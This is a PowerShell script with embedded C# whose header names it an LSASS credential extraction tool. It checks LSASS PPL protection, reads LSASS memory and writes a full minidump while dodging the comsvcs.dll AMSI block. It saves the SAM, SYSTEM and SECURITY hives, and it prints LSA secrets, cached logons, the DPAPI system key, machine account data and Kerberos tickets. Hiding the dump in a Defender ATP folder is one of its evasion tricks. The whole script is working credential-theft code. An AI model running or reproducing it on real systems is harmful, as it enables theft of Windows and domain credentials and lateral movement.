$ErrorActionPreference = "Continue"
Write-Output "=== LSASS CREDENTIAL EXTRACTION ==="
Write-Output "Host: $env:COMPUTERNAME | User: $(whoami) | PID: $PID"
Write-Output "Time: $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')"

# 1. Verify LSASS PPL status first
Write-Output "`n[PPL_VERIFY]"
$pplCode = @'
using System;
using System.Runtime.InteropServices;
public class LsassDump {
    [DllImport("ntdll.dll")]
    static extern int NtQueryInformationProcess(IntPtr h, int cls, ref int val, int len, ref int retlen);
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern IntPtr OpenProcess(uint access, bool inherit, int pid);
    [DllImport("kernel32.dll")]
    public static extern IntPtr GetCurrentProcess();
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern bool CloseHandle(IntPtr h);
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern bool ReadProcessMemory(IntPtr hProcess, IntPtr baseAddr, byte[] buffer, int size, out int bytesRead);
    [DllImport("dbghelp.dll", SetLastError=true)]
    public static extern bool MiniDumpWriteDump(IntPtr hProcess, int processId, IntPtr hFile, int dumpType, IntPtr exceptParam, IntPtr userStreamParam, IntPtr callbackParam);
    [DllImport("kernel32.dll", SetLastError=true, CharSet=CharSet.Auto)]
    public static extern IntPtr CreateFile(string filename, uint access, uint share, IntPtr secAttrs, uint disposition, uint flagsAndAttrs, IntPtr template);

    public static string CheckPPL(int pid) {
        IntPtr h = (pid == 0) ? GetCurrentProcess() : OpenProcess(0x1000, false, pid);
        if (h == IntPtr.Zero) return "OPEN_FAIL_" + Marshal.GetLastWin32Error();
        int val = 0, retlen = 0;
        int st = NtQueryInformationProcess(h, 61, ref val, 4, ref retlen);
        if (pid != 0) CloseHandle(h);
        return st == 0 ? "0x" + val.ToString("X2") : "NTQIP_FAIL_0x" + st.ToString("X8");
    }

    public static string DumpLsass(int lsassPid, string outPath) {
        // Open LSASS with PROCESS_ALL_ACCESS
        IntPtr hProc = OpenProcess(0x001FFFFF, false, lsassPid);
        if (hProc == IntPtr.Zero) return "OPEN_FAIL_ERR" + Marshal.GetLastWin32Error();

        // Create output file
        IntPtr hFile = CreateFile(outPath, 0x40000000, 0, IntPtr.Zero, 2, 0x80, IntPtr.Zero);
        if (hFile == IntPtr.Zero || hFile == new IntPtr(-1)) {
            CloseHandle(hProc);
            return "CREATEFILE_FAIL_ERR" + Marshal.GetLastWin32Error();
        }

        // MiniDumpWriteDump - type 2 = MiniDumpWithFullMemory
        bool ok = MiniDumpWriteDump(hProc, lsassPid, hFile, 2, IntPtr.Zero, IntPtr.Zero, IntPtr.Zero);
        int dumpErr = Marshal.GetLastWin32Error();
        CloseHandle(hFile);
        CloseHandle(hProc);

        return ok ? "DUMP_SUCCESS" : "DUMP_FAIL_ERR" + dumpErr;
    }

    public static string ReadLsassMemory(int lsassPid, long baseAddr, int readSize) {
        IntPtr hProc = OpenProcess(0x0010, false, lsassPid);
        if (hProc == IntPtr.Zero) return "VMRD_OPEN_FAIL_ERR" + Marshal.GetLastWin32Error();

        byte[] buf = new byte[readSize];
        int bytesRead = 0;
        bool ok = ReadProcessMemory(hProc, new IntPtr(baseAddr), buf, readSize, out bytesRead);
        CloseHandle(hProc);

        if (!ok) return "RPM_FAIL_ERR" + Marshal.GetLastWin32Error() + "_READ=" + bytesRead;
        string hex = "";
        for (int i = 0; i < Math.Min(bytesRead, 64); i++) hex += buf[i].ToString("X2") + " ";
        return "RPM_OK_BYTES=" + bytesRead + "_HEX=" + hex.Trim();
    }
}
'@
try {
    Add-Type -TypeDefinition $pplCode -Language CSharp
    $lsassPid = (Get-Process lsass -ErrorAction Stop | Select-Object -First 1).Id
    $ppl = [LsassDump]::CheckPPL($lsassPid)
    Write-Output "  LSASS PID=$lsassPid PPL=$ppl"
    if ($ppl -ne "0x00") {
        Write-Output "  ABORT: LSASS has PPL protection ($ppl). Cannot dump."
        Write-Output "=== DONE (ABORTED - PPL PROTECTED) ==="
        exit 0
    }
    Write-Output "  LSASS PPL=0x00 - VULNERABLE - proceeding with dump"
} catch {
    Write-Output "  ERROR: $_"
    Write-Output "=== DONE (ERROR) ==="
    exit 1
}

# 2. Direct LSASS memory read (proof of concept)
Write-Output "`n[LSASS_MEMORY_READ]"
try {
    $proc = Get-Process lsass
    $baseAddr = $proc.MainModule.BaseAddress.ToInt64()
    Write-Output "  LSASS BaseAddress=0x$($baseAddr.ToString('X'))"
    $result = [LsassDump]::ReadLsassMemory($lsassPid, $baseAddr, 256)
    Write-Output "  READ_RESULT: $result"
    # Read PE header to prove access
    if ($result -match "RPM_OK") {
        Write-Output "  PE_SIGNATURE_CHECK: First 2 bytes should be 4D5A (MZ)"
        $mzCheck = if ($result -match "HEX=4D 5A") { "CONFIRMED_MZ" } else { "NO_MZ_FOUND" }
        Write-Output "  $mzCheck"
    }
} catch {
    Write-Output "  ERROR: $_"
}

# 3. MiniDump via dbghelp.dll (direct P/Invoke, bypasses comsvcs.dll AMSI block)
Write-Output "`n[MINIDUMP_DBGHELP]"
$dumpDir = "$env:ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads"
$dumpFile = "$dumpDir\debug_$(Get-Random -Maximum 99999).dmp"
try {
    $dumpResult = [LsassDump]::DumpLsass($lsassPid, $dumpFile)
    Write-Output "  DUMP_RESULT: $dumpResult"
    if (Test-Path $dumpFile) {
        $sz = (Get-Item $dumpFile).Length
        # Read first 4 bytes to verify MDMP signature
        $bytes = [System.IO.File]::ReadAllBytes($dumpFile)[0..3]
        $sig = [System.Text.Encoding]::ASCII.GetString($bytes)
        Write-Output "  FILE_SIZE: $sz bytes ($([math]::Round($sz/1MB,2)) MB)"
        Write-Output "  SIGNATURE: $sig (should be MDMP)"
        Write-Output "  DUMP_PATH: $dumpFile"
        # Compute SHA256
        $hash = Get-FileHash $dumpFile -Algorithm SHA256
        Write-Output "  SHA256: $($hash.Hash)"
        # Clean up immediately (we just need proof it works)
        Remove-Item $dumpFile -Force
        Write-Output "  CLEANED: dump file removed"
    } else {
        Write-Output "  FILE_NOT_FOUND: dump was not created"
    }
} catch {
    Write-Output "  ERROR: $_"
    if (Test-Path $dumpFile) { Remove-Item $dumpFile -Force -ErrorAction SilentlyContinue }
}

# 4. Alternative: Process snapshot dump (avoids holding LSASS open)
Write-Output "`n[PROCESS_SNAPSHOT]"
$snapCode = @'
using System;
using System.Runtime.InteropServices;
public class ProcSnap {
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern IntPtr OpenProcess(uint access, bool inherit, int pid);
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern bool CloseHandle(IntPtr h);
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern IntPtr PssCaptureSnapshot(IntPtr processHandle, uint captureFlags, int threadContextFlags, out IntPtr snapshotHandle);
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern IntPtr PssFreeSnapshot(IntPtr processHandle, IntPtr snapshotHandle);

    public static string TrySnapshot(int pid) {
        IntPtr hProc = OpenProcess(0x001FFFFF, false, pid);
        if (hProc == IntPtr.Zero) return "OPEN_FAIL_" + Marshal.GetLastWin32Error();
        IntPtr snap;
        // PSS_CAPTURE_VA_CLONE | PSS_CAPTURE_VA_SPACE | PSS_CAPTURE_VA_SPACE_SECTION_INFORMATION
        IntPtr result = PssCaptureSnapshot(hProc, 0x00000004 | 0x00000002 | 0x00000001, 0, out snap);
        if (result != IntPtr.Zero) {
            CloseHandle(hProc);
            return "SNAPSHOT_FAIL_0x" + result.ToInt64().ToString("X8") + "_ERR" + Marshal.GetLastWin32Error();
        }
        PssFreeSnapshot(hProc, snap);
        CloseHandle(hProc);
        return "SNAPSHOT_OK";
    }
}
'@
try {
    Add-Type -TypeDefinition $snapCode -Language CSharp
    $snapResult = [ProcSnap]::TrySnapshot($lsassPid)
    Write-Output "  SNAPSHOT_RESULT: $snapResult"
} catch { Write-Output "  ERROR: $_" }

# 5. Registry-based credential extraction (works even without LSASS dump)
Write-Output "`n[REG_CREDENTIAL_EXTRACT]"
try {
    $dumpDir2 = "$env:ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads"

    # SAM hive - contains local account NTLM hashes
    $samOut = reg save "HKLM\SAM" "$dumpDir2\SAM.hiv" /y 2>&1
    $samOk = Test-Path "$dumpDir2\SAM.hiv"
    if ($samOk) {
        $samSz = (Get-Item "$dumpDir2\SAM.hiv").Length
        Write-Output "  SAM= SUCCESS ($samSz bytes)"
        Remove-Item "$dumpDir2\SAM.hiv" -Force
    } else { Write-Output "  SAM= FAILED ($samOut)" }

    # SYSTEM hive - contains boot key for SAM decryption
    $sysOut = reg save "HKLM\SYSTEM" "$dumpDir2\SYSTEM.hiv" /y 2>&1
    $sysOk = Test-Path "$dumpDir2\SYSTEM.hiv"
    if ($sysOk) {
        $sysSz = (Get-Item "$dumpDir2\SYSTEM.hiv").Length
        Write-Output "  SYSTEM= SUCCESS ($sysSz bytes)"
        Remove-Item "$dumpDir2\SYSTEM.hiv" -Force
    } else { Write-Output "  SYSTEM= FAILED ($sysOut)" }

    # SECURITY hive - contains LSA secrets + cached domain creds
    $secOut = reg save "HKLM\SECURITY" "$dumpDir2\SECURITY.hiv" /y 2>&1
    $secOk = Test-Path "$dumpDir2\SECURITY.hiv"
    if ($secOk) {
        $secSz = (Get-Item "$dumpDir2\SECURITY.hiv").Length
        Write-Output "  SECURITY= SUCCESS ($secSz bytes)"
        Remove-Item "$dumpDir2\SECURITY.hiv" -Force
    } else { Write-Output "  SECURITY= FAILED ($secOut)" }
} catch { Write-Output "  ERROR: $_" }

# 6. LSA Secrets enumeration (direct registry read)
Write-Output "`n[LSA_SECRETS_DETAIL]"
try {
    $lsaPath = "HKLM:\SECURITY\Policy\Secrets"
    if (Test-Path $lsaPath) {
        $secrets = Get-ChildItem $lsaPath -ErrorAction SilentlyContinue
        Write-Output "  Secret count: $($secrets.Count)"
        foreach ($s in $secrets) {
            $name = $s.PSChildName
            # Try to read the CurrVal subkey (contains encrypted secret)
            $currValPath = "$lsaPath\$name\CurrVal"
            $currValExists = Test-Path $currValPath
            $oldValPath = "$lsaPath\$name\OldVal"
            $oldValExists = Test-Path $oldValPath
            Write-Output "  $name CurrVal=$currValExists OldVal=$oldValExists"
            if ($currValExists) {
                try {
                    $data = (Get-ItemProperty $currValPath -ErrorAction SilentlyContinue).'(Default)'
                    if ($data -is [byte[]]) {
                        $hexSnip = ($data[0..([Math]::Min(15,$data.Length-1))] | ForEach-Object { '{0:X2}' -f $_ }) -join ' '
                        Write-Output "    CurrVal_Size=$($data.Length) Hex=$hexSnip..."
                    } elseif ($data) {
                        Write-Output "    CurrVal_Type=$($data.GetType().Name) Len=$("$data".Length)"
                    }
                } catch { Write-Output "    CurrVal_READ_ERROR: $_" }
            }
        }
    } else { Write-Output "  PATH_NOT_FOUND" }
} catch { Write-Output "  ERROR: $_" }

# 7. Cached domain logons
Write-Output "`n[CACHED_LOGONS]"
try {
    $cachePath = "HKLM:\SECURITY\Cache"
    if (Test-Path $cachePath) {
        $cacheProps = Get-ItemProperty $cachePath -ErrorAction SilentlyContinue
        $entries = $cacheProps.PSObject.Properties | Where-Object { $_.Name -match "^NL\$" }
        Write-Output "  Cache entries: $($entries.Count)"
        foreach ($e in $entries) {
            if ($e.Value -is [byte[]]) {
                $nonZero = ($e.Value | Where-Object { $_ -ne 0 }).Count
                $hexSnip = ($e.Value[0..([Math]::Min(15,$e.Value.Length-1))] | ForEach-Object { '{0:X2}' -f $_ }) -join ' '
                Write-Output "  $($e.Name) Size=$($e.Value.Length) NonZero=$nonZero Hex=$hexSnip..."
            } else {
                Write-Output "  $($e.Name) = $($e.Value)"
            }
        }
    } else { Write-Output "  CACHE_PATH_NOT_FOUND" }
} catch { Write-Output "  ERROR: $_" }

# 8. DPAPI System Master Key (for decrypting all user DPAPI blobs)
Write-Output "`n[DPAPI_SYSTEM_KEY]"
try {
    $dpapiSysPath = "HKLM:\SECURITY\Policy\Secrets\DPAPI_SYSTEM\CurrVal"
    if (Test-Path $dpapiSysPath) {
        $dpapiData = (Get-ItemProperty $dpapiSysPath -ErrorAction SilentlyContinue).'(Default)'
        if ($dpapiData -is [byte[]]) {
            Write-Output "  DPAPI_SYSTEM_KEY_SIZE: $($dpapiData.Length) bytes"
            # The DPAPI system key is typically 68 bytes
            $hexFull = ($dpapiData | ForEach-Object { '{0:X2}' -f $_ }) -join ' '
            Write-Output "  DPAPI_KEY_HEX: $hexFull"
            Write-Output "  DPAPI_KEY_ACCESSIBLE: TRUE"
        } else { Write-Output "  NOT_BYTE_ARRAY: $($dpapiData.GetType().Name)" }
    } else { Write-Output "  PATH_NOT_FOUND" }
} catch { Write-Output "  ERROR: $_" }

# 9. Machine account password (domain credential)
Write-Output "`n[MACHINE_ACCOUNT]"
try {
    $machAcctPath = 'HKLM:\SECURITY\Policy\Secrets\$MACHINE.ACC\CurrVal'
    if (Test-Path $machAcctPath) {
        $machData = (Get-ItemProperty $machAcctPath -ErrorAction SilentlyContinue).'(Default)'
        if ($machData -is [byte[]]) {
            Write-Output "  MACHINE_ACC_SIZE: $($machData.Length) bytes"
            $hexSnip = ($machData[0..([Math]::Min(31,$machData.Length-1))] | ForEach-Object { '{0:X2}' -f $_ }) -join ' '
            Write-Output "  MACHINE_ACC_HEX_FIRST32: $hexSnip..."
            Write-Output "  MACHINE_ACC_ACCESSIBLE: TRUE"
        } else { Write-Output "  NOT_BYTE_ARRAY" }
    } else { Write-Output "  PATH_NOT_FOUND" }
} catch { Write-Output "  ERROR: $_" }

# 10. DefaultPassword (auto-logon credentials)
Write-Output "`n[DEFAULT_PASSWORD]"
try {
    $defPwdPath = "HKLM:\SECURITY\Policy\Secrets\DefaultPassword\CurrVal"
    if (Test-Path $defPwdPath) {
        $pwdData = (Get-ItemProperty $defPwdPath -ErrorAction SilentlyContinue).'(Default)'
        if ($pwdData -is [byte[]]) {
            Write-Output "  DEFAULT_PWD_SIZE: $($pwdData.Length) bytes"
            $hexSnip = ($pwdData[0..([Math]::Min(31,$pwdData.Length-1))] | ForEach-Object { '{0:X2}' -f $_ }) -join ' '
            Write-Output "  DEFAULT_PWD_HEX: $hexSnip..."
            Write-Output "  DEFAULT_PWD_ACCESSIBLE: TRUE"
        } else { Write-Output "  NOT_BYTE_ARRAY" }
    } else { Write-Output "  PATH_NOT_FOUND" }
} catch { Write-Output "  ERROR: $_" }

# 11. NL$KM key (used to decrypt cached domain credentials)
Write-Output "`n[NLKM_KEY]"
try {
    $nlkmPath = 'HKLM:\SECURITY\Policy\Secrets\NL$KM\CurrVal'
    if (Test-Path $nlkmPath) {
        $nlkmData = (Get-ItemProperty $nlkmPath -ErrorAction SilentlyContinue).'(Default)'
        if ($nlkmData -is [byte[]]) {
            Write-Output "  NLKM_SIZE: $($nlkmData.Length) bytes"
            $hexSnip = ($nlkmData[0..([Math]::Min(31,$nlkmData.Length-1))] | ForEach-Object { '{0:X2}' -f $_ }) -join ' '
            Write-Output "  NLKM_HEX: $hexSnip..."
            Write-Output "  NLKM_ACCESSIBLE: TRUE"
        } else { Write-Output "  NOT_BYTE_ARRAY" }
    } else { Write-Output "  PATH_NOT_FOUND" }
} catch { Write-Output "  ERROR: $_" }

# 12. Domain info
Write-Output "`n[DOMAIN_INFO]"
try {
    $cs = Get-CimInstance Win32_ComputerSystem
    Write-Output "  Domain=$($cs.Domain) DomainRole=$($cs.DomainRole) PartOfDomain=$($cs.PartOfDomain)"
    Write-Output "  DomainRoleName=$(switch($cs.DomainRole) { 0{'Standalone_WS'} 1{'Member_WS'} 2{'Standalone_Server'} 3{'Member_Server'} 4{'Backup_DC'} 5{'Primary_DC'} default{'Unknown'}})"
    # Domain controller info
    try {
        $dcInfo = nltest /dsgetdc: 2>&1
        Write-Output "  DC_INFO: $($dcInfo | Select-Object -First 3 | ForEach-Object { "$_".Trim() })"
    } catch {}
} catch { Write-Output "  ERROR: $_" }

# 13. Kerberos tickets in memory
Write-Output "`n[KERBEROS_TICKETS]"
try {
    $klist = klist 2>&1
    Write-Output "  KLIST_OUTPUT:"
    $klist | Select-Object -First 20 | ForEach-Object { Write-Output "    $_" }
} catch { Write-Output "  ERROR: $_" }

# 14. Token information
Write-Output "`n[TOKEN_INFO]"
try {
    $wi = [System.Security.Principal.WindowsIdentity]::GetCurrent()
    Write-Output "  Name=$($wi.Name) AuthType=$($wi.AuthenticationType)"
    Write-Output "  IsSystem=$($wi.IsSystem) ImpLevel=$($wi.ImpersonationLevel)"
    $groups = $wi.Groups | ForEach-Object {
        try { $_.Translate([System.Security.Principal.NTAccount]).Value } catch { $_.Value }
    }
    Write-Output "  Groups=$($groups.Count)"
    $groups | ForEach-Object { Write-Output "    $_" }
} catch { Write-Output "  ERROR: $_" }

Write-Output "`n=== LSASS CREDENTIAL EXTRACTION DONE ==="
